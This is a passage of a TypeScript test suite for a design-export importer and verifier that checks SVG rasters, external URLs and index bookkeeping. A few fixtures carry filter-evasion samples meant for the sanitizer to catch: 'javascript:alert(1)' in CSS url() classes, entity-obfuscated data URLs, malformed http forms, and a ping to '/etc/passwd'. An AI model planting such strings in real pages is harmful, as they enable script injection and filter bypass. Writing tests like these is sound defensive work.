          data: '<!DOCTYPE html><html><head><script src="https://cdn.example/tailwindcss/index.js"></script></head><body><div>x</div></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
      execFileSync(process.execPath, [script, zipPath, out], {
        encoding: 'utf8',
        env: { ...process.env, TMPDIR: customTmp },
      });
      expect(existsSync(join(out, 'Screen1/index.html'))).toBe(true);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(customTmp, { recursive: true, force: true });
    }
  });

  it('vectorizes embedded raster images in shared archive SVGs', async () => {
    const tile = await sharp({
      create: { width: 2, height: 2, channels: 4, background: { r: 20, g: 200, b: 40, alpha: 1 } },
    }).png().toBuffer();
    const embedded = `<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4" viewBox="0 0 4 4"><image id="tile" width="4" height="4" href="data:image/png;base64,${tile.toString('base64')}"/></svg>`;
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/embedded.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/embedded.svg', data: embedded },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      const sharedDir = join(out, '_shared/assets');
      const svgs = readdirSync(sharedDir).filter((name) => name.endsWith('.svg'));
      expect(svgs).toHaveLength(1);
      const content = readFileSync(join(sharedDir, svgs[0]), 'utf8');
      expect(findEmbeddedRasterSvg(content)).toBeNull();
      expect(content).not.toMatch(/data:image|<image\b/i);
      expect(content).toContain('width="4" height="4"');
      expect(content).toContain('<path');
      expect(readFileSync(join(out, 'Screen1/index.html'), 'utf8')).toContain(svgs[0]);
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('accepts shared archive SVGs whose raster-like markup is commented or text', () => {
    const commented = '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><!-- <image href="data:image/png;base64,AAAA"/> --><!-- &lt;image&gt; --><![CDATA[<feImage href="data:image/png;base64,AAAA"/>]]><style>/* data:image/png;base64,AAAA */</style><text>&lt;image&gt;</text></svg>';
    for (const svgText of [
      '<svg><!-- <image href="data:image/png;base64,AAAA"/> --></svg>',
      '<svg><!-- &lt;image&gt; --></svg>',
      '<svg><![CDATA[<feImage href="data:image/png;base64,AAAA"/>]]></svg>',
      '<svg><text>&lt;image&gt;</text></svg>',
      commented,
    ]) {
      expect(findEmbeddedRasterSvg(svgText)).toBeNull();
    }
    expect(findEmbeddedRasterSvg('<svg style="fill:url(data:im&#9;age/png;base64,AAAA)"/></svg>')).toBe('data:image');
    expect(findEmbeddedRasterSvg('<svg><style>/* data:image/png;base64,AAAA */</style></svg>')).toBeNull();
    expect(findEmbeddedRasterSvg('<svg><style>.x{content:"data:image/png;base64,AAAA"}</style></svg>')).toBeNull();
    expect(findEmbeddedRasterSvg('<svg><style>.x{background:url(data:image/png;base64,AAAA)}</style></svg>')).toBe('data:image');
    const malformedResult = findEmbeddedRasterSvg('<svg><style>.x{fill:red}</style x></svg>');
    expect(malformedResult).toBe('malformed style closing tag');
    if (malformedResult === 'malformed style closing tag') {
      expect(malformedResult.length).toBeGreaterThan(0);
    }

    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/commented.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/commented.svg', data: commented },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      const sharedDir = join(out, '_shared/assets');
      const svgs = readdirSync(sharedDir).filter((name) => name.endsWith('.svg'));
      expect(svgs).toHaveLength(1);
      expect(findEmbeddedRasterSvg(readFileSync(join(sharedDir, svgs[0]), 'utf8'))).toBeNull();
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects malformed embedded rasters in shared archive SVGs', () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><image id="tile" width="4" height="4" href="data:image/png;base64,bm90YXBuZw=="/></svg>';
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/bad.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/bad.svg', data: badSvg },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/unsupported embedded raster in shared SVG asset/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects malformed style closing tags that hide CSS rasters in shared archive SVGs', () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><style>.x { background: url(data:image/png;base64,AAAA); }</style x></svg>';
    expect(findEmbeddedRasterSvg(badSvg)).toBe('data:image');
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/bad.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/bad.svg', data: badSvg },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/malformed style closing tag in shared SVG asset.*embedded raster/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects entity-obfuscated feImage rasters in shared archive SVGs', () => {
    const badSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><feImage href="data:im&#9;age/png;base64,AAAA"/></svg>';
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/embedded.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/embedded.svg', data: badSvg },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/embedded raster remains in shared SVG asset .*: <feImage>/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });
});

describe('design-verify-1230', () => {
  it('uses the screen-specific floor only for the sparse report-header design note', () => {
    expect(minimumRenderedElementCount('DesignSpec_ReportHeaderBackground')).toBe(11);
    expect(minimumRenderedElementCount('LightTheme_Baseline')).toBe(20);
  });

  it('extracts local references from HTML attributes and style blocks', () => {
    const refs = extractHtmlRefs(`<!DOCTYPE html><html><head>
<link rel="stylesheet" href="../_shared/app.css">
<style>@font-face { src: url("../_shared/fonts/a.woff2"); } .b{background:url(//cdn.example/x.png)}</style>
<script src="../_shared/tailwind-play.js"></script></head><body>
<img src="../_shared/assets/a.svg" srcset="../_shared/assets/b.png 1x, ../_shared/assets/c.png 2x">
<div style="background-image:url('../_shared/assets/d.png')"></div>
</body></html>`);
    const names = refs.map((r) => r.ref);
    expect(names).toContain('../_shared/app.css');
    expect(names).toContain('../_shared/fonts/a.woff2');
    expect(names).toContain('../_shared/tailwind-play.js');
    expect(names).toContain('../_shared/assets/a.svg');
    expect(names).toContain('../_shared/assets/b.png');
    expect(names).toContain('../_shared/assets/c.png');
    expect(names).toContain('../_shared/assets/d.png');
    expect(names).toContain('//cdn.example/x.png');
  });

  it('extracts class arbitrary CSS references and reports missing assets', () => {
    const refs = extractHtmlRefs('<div class="p-4 [background-image:url(../_shared/assets/missing.png)]"></div>');
    expect(refs.map((ref) => [ref.kind, ref.ref])).toEqual([
      ['div class url', '../_shared/assets/missing.png'],
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><div class="[background-image:url(../_shared/assets/missing.png)]"></div></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.missing).toBe(1);
      expect(r.errors.join('\n')).toContain('missing.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects raster references and shared raster files while allowing screenshot.png', () => {
    const raster = verifyPng(2, 2);
    const rasterHash = createHash('sha1').update(raster).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body>'
        + '<img src="assets/a.png">'
        + '<img src="../_shared/assets/pic.webp">'
        + '<img src="data:image/png;base64,AAAA">'
        + '</body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        src: 'assets/b.jpg',
        ping: '../_shared/assets/c.gif assets/d.svg',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${rasterHash}.png`]: raster,
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('img src is a raster reference in SVG-only batch: assets/a.png');
      expect(errors).toContain('img src is a raster reference in SVG-only batch: ../_shared/assets/pic.webp');
      expect(errors).toContain('img src is a disallowed data URL: data:image/png;base64,AAAA');
      expect(errors).toContain('arkUIDSL src is a raster reference in SVG-only batch: assets/b.jpg');
      expect(errors).toContain('arkUIDSL asset is a raster reference in SVG-only batch: ../_shared/assets/c.gif');
      expect(res.globalErrors.join('\n')).toContain(`raster file in shared assets: _shared/assets/${rasterHash}.png`);
      expect(res.globalErrors.join('\n')).not.toContain('screenshot.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('extracts and verifies utility arbitrary class values and CSS escapes', () => {
    const utility = extractHtmlRefs('<div class="bg-[url(../_shared/assets/a.png)] hover:bg-[url(../_shared/assets/b.png)] before:content-[url(../_shared/assets/c.png)]"></div>');
    expect(utility.map((ref) => [ref.kind, ref.ref])).toEqual([
      ['div class url', '../_shared/assets/a.png'],
      ['div class url', '../_shared/assets/b.png'],
      ['div class url', '../_shared/assets/c.png'],
    ]);
    const escaped = String.raw`<div class="[content:u\72 l(../_shared/assets/escaped.png)]"></div>`;
    expect(extractHtmlRefs(escaped).map((ref) => [ref.kind, ref.ref])).toEqual([
      ['div class url', '../_shared/assets/escaped.png'],
    ]);
    expect(findActiveHtmlContent('<div class="bg-[url(javascript:alert(1))]"></div>')).toHaveLength(1);
    expect(findActiveHtmlContent(String.raw`<div class="[content:u\72 l(javascript:alert(1))]"></div>`)).toHaveLength(1);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><div class="bg-[url(../_shared/assets/util.svg)] hover:bg-[url(../_shared/assets/missing.svg)] before:content-[url(../_shared/assets/util2.svg)] [content:u\\72 l(../_shared/assets/escaped-missing.svg)]"></div></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/util.svg': svg(2, 2),
      '_shared/assets/util2.svg': svg(3, 3),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.refs).toBe(4);
      expect(r.missing).toBe(2);
      expect(r.errors.join('\n')).toContain('missing.svg');
      expect(r.errors.join('\n')).toContain('escaped-missing.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('reports missing direct asset paths in non-src JSON string properties', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        styles: { backgroundImage: 'assets/missing.png' },
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.missing).toBe(1);
      expect(r.errors.join('\n')).toContain('missing.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('reports missing local CSS, font, script, and image references', () => {
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><head>
<link rel="stylesheet" href="../_shared/missing.css">
<style>@font-face { src: url("../_shared/fonts/missing.woff2"); }</style>
<script src="../_shared/tailwind-play.js"></script></head>
<body><img src="../_shared/assets/missing.svg"></body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.refs).toBe(4);
      expect(r.missing).toBe(4);
      const errors = r.errors.join('\n');
      for (const name of ['missing.css', 'missing.woff2', 'tailwind-play.js', 'missing.svg']) {
        expect(errors).toContain(name);
      }
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('reports external, protocol-relative, entity, and JSON-escaped URLs but allows namespaces, data, and comments', () => {
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><head>
<style>/* //comment */ .x{background:url(//cdn.example/bg.png)}</style>
<script src="//cdn.example/tailwind.js"></script>
<script>var x=1;//comment
foo();</script></head><body>
<img src="https://cdn.example/pic.png">
<img src="&#104;ttps://cdn.example/entity.png">
<svg xmlns="http://www.w3.org/2000/svg"><image href="data:image/png;base64,aHR0cHM6Ly9leGFtcGxl" /></svg>
<a href="#section">ok</a>
</body></html>`,
      'Screen1/arkUIDSL.json': JSON.stringify({
        styles: {
          backgroundImage: 'url(//cdn.example/json-bg.png)',
          maskImage: 'url(\\u002f\\u002fcdn.example/json2.png)',
          data: 'url(data:image/png;base64,aHR0cHM6Ly9leGFtcGxl)',
        },
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      const errors = r.errors.join('\n');
      for (const url of [
        '//cdn.example/bg.png', '//cdn.example/tailwind.js', 'https://cdn.example/pic.png',
        'https://cdn.example/entity.png', '//cdn.example/json-bg.png', '//cdn.example/json2.png',
      ]) {
        expect(errors).toContain(url);
      }
      expect(errors).not.toContain('//comment');
      expect(errors).not.toContain('w3.org/2000/svg');
      expect(errors).toContain('disallowed data URL: data:image/png;base64,aHR0cHM6Ly9leGFtcGxl');
      expect(r.external).toBe(6);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('detects WHATWG special-scheme http forms and ping URL attributes', () => {
    const urls = [
      'http:127.0.0.1:8123/x',
      'http:/127.0.0.1:8123/x',
      'http:\\\\127.0.0.1:8123/x',
    ];
    for (const url of urls) {
      expect(findExternalUrls(`<a href="${url}">x</a>`).length).toBe(1);
      expect(verifyFindExternalUrls(`<a href="${url}">x</a>`).length).toBe(1);
      expect(verifyFindExternalUrls(url).length).toBe(1);
      const fixed = applyHtmlFixes(
        `<!DOCTYPE html><html><body><a href="${url}" ping="${url}">x</a></body></html>`,
        { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() },
      );
      expect(fixed).not.toContain('127.0.0.1');
      expect(findExternalUrls(fixed)).toEqual([]);
    }
    const pingRefs = extractHtmlRefs('<a ping="https://cdn.example/ping">x</a>');
    expect(pingRefs).toEqual([{ ref: 'https://cdn.example/ping', kind: 'a ping' }]);
    const fixedPing = applyHtmlFixes(
      '<!DOCTYPE html><html><body><a href="#x" ping="/etc/passwd">x</a></body></html>',
      { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() },
    );
    expect(fixedPing).not.toContain('ping=');
  });

  it('reports shared-asset hash mismatches and duplicate content', () => {
    const html = '<!DOCTYPE html><html><body></body></html>';
    const duplicate = Buffer.from('duplicate svg');
    const hash = createHash('sha1').update(duplicate).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': html,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/aaaaaaaaaaaa.svg`]: Buffer.from('mismatch'),
      [`_shared/assets/${hash}.svg`]: duplicate,
      [`_shared/assets/bbbbbbbbbbbb.svg`]: duplicate,
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.sharedHashMismatch).toBeGreaterThanOrEqual(2);
      expect(res.globalErrors.join('\n')).toContain('hash/name mismatches');
      expect(res.globalErrors.join('\n')).toContain('duplicate content groups');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('regenerates 1230 DESIGN_INDEX counts from the generated tree', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><img src="../_shared/assets/aaaaaaaaaaaa.svg"><img src="../_shared/assets/aaaaaaaaaaaa.svg"><img src="../_shared/assets/bbbbbbbbbbbb.png"></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/aaaaaaaaaaaa.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>',
      '_shared/assets/bbbbbbbbbbbb.png': verifyPng(1, 1),
    }, { dirs: ['_shared/assets'] });
    const indexPath = join(root, 'DESIGN_INDEX.md');
    try {
      writeFileSync(indexPath, `<!-- design-screens:1230:start -->
(33 screens, 9
content-hash shared assets)
| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 7 shared, 0 local |
| \`RemovedScreen\` | Gone | screenshot.png | assets: 4 shared, 0 local |
<!-- design-screens:1230:end -->
`);
      const updated = updateDesignIndex1230(root, indexPath, { readFileSync, writeFileSync });
      expect(updated.total).toBe(2);
      expect(updated.screens.get('Screen1')).toBe(2);
      expect(updated.changed).toBe(true);
      const text = readFileSync(indexPath, 'utf8');
      expect(text).toContain('(1 screens, 2\ncontent-hash shared assets)');
      expect(text).toContain('| `Screen1` | One | screenshot.png | assets: 2 shared, 0 local |');
      expect(text).not.toContain('RemovedScreen');
      expect(updateDesignIndex1230(root, indexPath).changed).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('commits DESIGN_INDEX counts only after output install succeeds', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-index-commit-'));
    try {
      const staging = join(work, 'staging');
      const screenDir = join(staging, 'Screen1');
      const assetsDir = join(staging, '_shared/assets');
      mkdirSync(screenDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      const svgData = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>');
      const svgName = sharedAssetName(svgData, 'svg');
      writeFileSync(join(assetsDir, svgName), svgData);
      writeFileSync(join(screenDir, 'index.html'),
        `<!DOCTYPE html><html><body><img src="../_shared/assets/${svgName}"></body></html>`);
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      const indexPath = join(work, 'DESIGN_INDEX.md');
      const stale = `<!-- design-screens:1230:start -->
(33 screens, 9
content-hash shared assets)
| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 7 shared, 0 local |
<!-- design-screens:1230:end -->
`;
      writeFileSync(indexPath, stale);
      const out = join(work, 'out');
      const failRename = (() => { throw new Error('install failed'); }) as typeof renameSync;
      expect(() => commitOutput(staging, out, {
        indexPath, ops: { renameSync: failRename },
      })).toThrow('install failed');
      expect(readFileSync(indexPath, 'utf8')).toBe(stale);
      commitOutput(staging, out, { indexPath });
      const text = readFileSync(indexPath, 'utf8');
      expect(text).toContain('(1 screens, 1\ncontent-hash shared assets)');
      expect(text).toContain("| `Screen1` | One | screenshot.png | assets: 1 shared, 0 local |");
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('restores previous output and index when DESIGN_INDEX write fails', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-index-write-fail-'));
    try {
      const staging = join(work, 'staging');
      const screenDir = join(staging, 'Screen1');
      const assetsDir = join(staging, '_shared/assets');
      mkdirSync(screenDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      const svgData = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>');
      const svgName = sharedAssetName(svgData, 'svg');
      writeFileSync(join(assetsDir, svgName), svgData);
      writeFileSync(join(screenDir, 'index.html'),
        `<!DOCTYPE html><html><body><img src="../_shared/assets/${svgName}"></body></html>`);
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      const out = join(work, 'out');
      mkdirSync(out, { recursive: true });
      writeFileSync(join(out, 'old.txt'), 'old output');
      const indexPath = join(work, 'DESIGN_INDEX.md');
      const stale = `<!-- design-screens:1230:start -->
(33 screens, 9
content-hash shared assets)
| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 7 shared, 0 local |
<!-- design-screens:1230:end -->
`;
      writeFileSync(indexPath, stale);
      const failWrite = (() => { throw new Error('index write failed'); }) as typeof writeFileSync;
      expect(() => commitOutput(staging, out, {
        indexPath, ops: { existsSync, readFileSync, writeFileSync: failWrite },
      })).toThrow('index write failed');
      expect(readFileSync(join(out, 'old.txt'), 'utf8')).toBe('old output');
      expect(existsSync(join(out, 'Screen1'))).toBe(false);
      expect(readFileSync(indexPath, 'utf8')).toBe(stale);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects a missing DESIGN_INDEX before installing output', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-index-missing-file-'));
    try {
      const staging = join(work, 'staging');
      const screenDir = join(staging, 'Screen1');
      mkdirSync(screenDir, { recursive: true });
      writeFileSync(join(screenDir, 'index.html'), '<!DOCTYPE html><html><body></body></html>');
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      const out = join(work, 'out');
      mkdirSync(out, { recursive: true });
      writeFileSync(join(out, 'old.txt'), 'old output');
      const indexPath = join(work, 'DESIGN_INDEX.md');
      expect(() => commitOutput(staging, out, { indexPath })).toThrow('DESIGN_INDEX.md missing');
      expect(readFileSync(join(out, 'old.txt'), 'utf8')).toBe('old output');
      expect(existsSync(join(out, 'Screen1'))).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects a renamed screen without a DESIGN_INDEX row before installing', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-index-missing-row-'));
    try {
      const staging = join(work, 'staging');
      const screenDir = join(staging, 'RenamedScreen');
      mkdirSync(screenDir, { recursive: true });
      writeFileSync(join(screenDir, 'index.html'), '<!DOCTYPE html><html><body></body></html>');
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      const out = join(work, 'out');
      mkdirSync(out, { recursive: true });
      writeFileSync(join(out, 'old.txt'), 'old output');
      const indexPath = join(work, 'DESIGN_INDEX.md');
      const stale = `<!-- design-screens:1230:start -->
(1 screens, 0
content-hash shared assets)
| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 0 shared, 0 local |
<!-- design-screens:1230:end -->
`;
      writeFileSync(indexPath, stale);
      expect(() => commitOutput(staging, out, { indexPath })).toThrow('DESIGN_INDEX.md missing row for screen: RenamedScreen');
      expect(readFileSync(join(out, 'old.txt'), 'utf8')).toBe('old output');
      expect(existsSync(join(out, 'RenamedScreen'))).toBe(false);
      expect(readFileSync(indexPath, 'utf8')).toBe(stale);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects stale DESIGN_INDEX rows for absent screens', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-index-'));
    try {
      const root = join(work, 'docs/ui/source/1230');
      const screenDir = join(root, 'Screen1');
      const assetsDir = join(root, '_shared/assets');
      mkdirSync(screenDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      const svgData = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>');
      const svgName = sharedAssetName(svgData, 'svg');
      writeFileSync(join(assetsDir, svgName), svgData);
      writeFileSync(join(screenDir, 'index.html'),
        `<!DOCTYPE html><html><body><img src="../_shared/assets/${svgName}"></body></html>`);
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      writeFileSync(join(work, 'docs/ui/DESIGN_INDEX.md'), `<!-- design-screens:1230:start -->
(1 screens, 1
content-hash shared assets)
| Folder | Design name | Screenshot | Assets |
|---|---|---|---|
| \`Screen1\` | One | screenshot.png | assets: 1 shared, 0 local |
| \`Ghost\` | Missing | screenshot.png | assets: 0 shared, 0 local |
<!-- design-screens:1230:end -->
`);
      const res = verifyBatchStatic(root);
      expect(res.globalErrors).toContain('DESIGN_INDEX.md has stale row for absent screen: Ghost');
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('requires DESIGN_INDEX.md for 1230 batches', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-index-'));
    try {
      const root = join(work, 'docs/ui/source/1230');
      const screenDir = join(root, 'Screen1');
      const assetsDir = join(root, '_shared/assets');
      mkdirSync(screenDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      const svgData = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>');
      const svgName = sharedAssetName(svgData, 'svg');
      writeFileSync(join(assetsDir, svgName), svgData);
      writeFileSync(join(screenDir, 'index.html'),
        `<!DOCTYPE html><html><body><img src="../_shared/assets/${svgName}"></body></html>`);
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      const res = verifyBatchStatic(root);
      expect(res.globalErrors).toContain('DESIGN_INDEX.md missing');
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('validates the 1230 DESIGN_INDEX screen count', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-verify-index-'));
    try {
      const root = join(work, 'docs/ui/source/1230');
      const screenDir = join(root, 'Screen1');
      const assetsDir = join(root, '_shared/assets');
      mkdirSync(screenDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      const svgData = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>');
      const svgName = sharedAssetName(svgData, 'svg');
      writeFileSync(join(assetsDir, svgName), svgData);
      writeFileSync(join(screenDir, 'index.html'),
        `<!DOCTYPE html><html><body><img src="../_shared/assets/${svgName}"></body></html>`);
      writeFileSync(join(screenDir, 'arkUIDSL.json'), '{}');
      writeFileSync(join(screenDir, 'screenshot.png'), verifyPng(10, 10));
      writeFileSync(join(work, 'docs/ui/DESIGN_INDEX.md'), `<!-- design-screens:1230:start -->
(2 screens, 1
content-hash shared assets)
